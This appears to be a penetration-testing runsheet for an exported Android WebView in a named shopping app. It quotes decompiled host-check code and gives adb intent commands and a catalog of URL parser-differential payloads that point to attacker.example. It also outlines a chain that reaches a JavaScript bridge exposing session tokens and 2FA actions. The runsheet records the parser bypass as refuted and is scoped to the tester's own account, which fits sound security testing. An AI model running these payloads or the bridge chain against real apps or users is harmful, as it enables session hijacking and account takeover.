# Runsheet — exported `WebViewActivity` host-allowlist parser-differential (2026-12-10)

**Status:** PARSER-DIFF **REFUTED (static, 2026-12-10)** — java.net.URI (the gate's recompute parser) throws/nulls/returns-attacker on all 15 R2 payloads; only `#@attacker`->www but Chromium loads www too. No bypass. **Forced-nav->IGABridge chain (R0+fallback via www XSS f13100531) REMAINS**, operator-fires on-device. Original staging below. **Scope:** `live.json confirmed:true`. **Class:**
request-manipulation / parser-differential (arsenal **T-0012**; dual-parser MAC-bypass anti-pattern).
**Source:** shop APK decompile `recon/active-recon-2026-12-10/apk-shop/decompiled/{a_o_urlValidator.java,WebViewActivity.java,JSBridge.java}`.
**Evidence dir:** `evidence/webview-parserdiff-2026-12-10/` (create on first fire).

---

## 0 · The gate (exact, from `a.o.d()`)
`WebViewActivity` is **exported, no permission** (any installed app / an App Link can start it) and loads
an intent-supplied `url` (VIEW data or extras `url`/`ImagesContract.URL`) into the **authenticated** WebView.
Before loadUrl it calls `a.o.d(host, url)`:
```
d(str/*host*/, str2/*url*/):
  reject if url blank
  URI uri = new java.net.URI(url); reject if scheme != https (ci)
  host = uri.getHost()
  if (str != blank && str.equals(host))                 // the caller-computed host must EQUAL java.net.URI host
      return host.equals(host_website==www.instant-gaming.com)   // and be www
             || b(host,url)                             // b(): `new ArrayList().contains(host)` -> ALWAYS false (DEAD CODE)
  return false
```
The caller computes `str` via **`android.net.Uri.getHost()`** (WebViewActivity) while `d()` recomputes via
**`java.net.URI.getHost()`**. So the gate = **both parsers must agree on host AND it must be www**. The
allowlist-extension (`b()`/`c()`) is dead (empty collections). Once loaded, **`IGABridge`** `@JavascriptInterface`
is attached to the page (`USER_DATA{user_id,usid,lang}`, `TWO_FA_ACTIVATION`, `LOGIN_GOOGLE/FACEBOOK(redirect_url)`,
`NATIVE_SHARE`, `CONSENT`; native→page `validateUAGToken(<token>)`).

## 1 · Hypothesis (impact-first)
A **three-way URL parser differential** — `android.net.Uri` AND `java.net.URI` both extract
`www.instant-gaming.com` (gate passes) but the **Chromium/WebView** URL resolver navigates to an
**attacker-controlled origin** — loads an arbitrary origin inside the *logged-in* WebView **with IGABridge
exposed**. Impact ceiling: attacker page reads A's **`usid`** (CSRF nonce) + USER_DATA, drives native
`LOGIN_*` with an attacker `redirect_url`, triggers `TWO_FA_ACTIVATION` → session/2FA abuse.
Fallback (no parser bypass): WebViewActivity is still a **forced-navigation primitive** to any `www` URL →
chains with any `www` open-redirect / reflected-XSS / GET-state-change (e.g. the filed CSP-less XSS
f13100531) to reach the same bridge.

## 2 · Preconditions
- Android device/emulator with **shop app `com.instantgaming.android` v10.0.33** installed, **logged in as A**
  (uid 33257291). `adb` access. (Controlled account only — the bridge data read is A's OWN.)
- An attacker origin you control that serves a **benign** marker page (logs `IGABridge` presence +
  `document.domain` to the page DOM / `console.log`; **no `alert()`** — native dialogs freeze WebViews).
  Alternatively a known `www` open-redirect for R3.
- Capture: `adb logcat` (WebView/console), the attacker-origin access log, screenshots.

## 3 · Ladder (one payload per fire; `am start` explicit intent)

**R0 · Forced-nav baseline (primitive works).**
```
adb shell am start -n com.instantgaming.android/.Activities.WebViewActivity \
  -a android.intent.action.VIEW \
  -d 'https://www.instant-gaming.com/en/account/' --es url 'https://www.instant-gaming.com/en/account/'
```
Oracle: the authenticated account page loads (confirms external control of the logged-in WebView target).

**R1 · Reject baseline (gate works).** Same, `url='https://attacker.example/'` → must be REJECTED (no load).
Establishes the control the bypass must defeat.

**R2 · Parser-differential catalog (the bypass).** Fire each as `--es url '<payload>'` (and also as `-d`).
Goal: `android.net.Uri`+`java.net.URI` see `www.instant-gaming.com`, Chromium navigates to `attacker.example`:
```
https://www.instant-gaming.com\.attacker.example/        https://www.instant-gaming.com\@attacker.example/
https://www.instant-gaming.com%5c.attacker.example/      https://www.instant-gaming.com%09.attacker.example/
https://www.instant-gaming.com%2f%2f@attacker.example/   https://attacker.example\www.instant-gaming.com/
https://www.instant-gaming.com%2523@attacker.example/    https://www.instant-gaming.com%00.attacker.example/
https://www.instant-gaming.com.attacker.example/         https://www.instant-gaming.com%E3%80%82attacker.example/   (ideographic full-stop)
https://www.instant-gaming.com%EF%BC%8Eattacker.example/ (fullwidth dot)   https://www.instant-gaming.com:443\@attacker.example/
```
(Vary with `\t`/`\r`/`\n` 0x09–0x0d injected before the dot; mixed `//`\\`; and an IP/`[::]` form.)
Oracle: a hit in the **attacker access log** + the marker page rendering inside the app = **bypass CONFIRMED**.

**R3 · Bridge exposure (gated on R2 hit OR via a www open-redirect/XSS).** On the attacker/reflected page,
read `window.IGABridge`/`window.webkit.messageHandlers.IGABridge` presence and request `USER_DATA`; print
the returned `usid`/user_id to the page DOM as the benign proof. **Stop at the marker** — do not call
`TWO_FA_ACTIVATION`/`LOGIN_*` for real, do not exfiltrate; one screenshot proving bridge reach = the ceiling.

## 4 · Oracles
- Bypass: attacker-origin access-log hit correlated to a specific R2 payload, WebView shows attacker content.
- Gate-intact (clean negative): every R2 payload → no load / stays on www / error (record which parser rejected).
- Bridge: `typeof window.IGABridge!=='undefined'` on a non-www origin + a USER_DATA echo (A's own usid) in the DOM.

## 5 · Floor / integrity
- On-device, controlled account A only. Benign DOM/console marker — **never `alert()`/`confirm()`** (freezes WebView).
- Stop the instant the oracle fires; no real 2FA/login action, no data exfil, no lateral use of A's usid.
- Raw: logcat + attacker log + screenshots → `evidence/webview-parserdiff-2026-12-10/`.

## 6 · Hand back
R0/R1 control verdicts · the R2 payload (if any) that navigated off-www + attacker-log evidence · R3 bridge-reach
screenshot · disposition (`confirmed` / `refuted` [gate holds all payloads] / `blocked`) for write-back to
arsenal T-0012 + memory. Note: a **refuted** parser-diff still leaves the forced-nav→(open-redirect/XSS)→bridge
chain open as a separate lead.
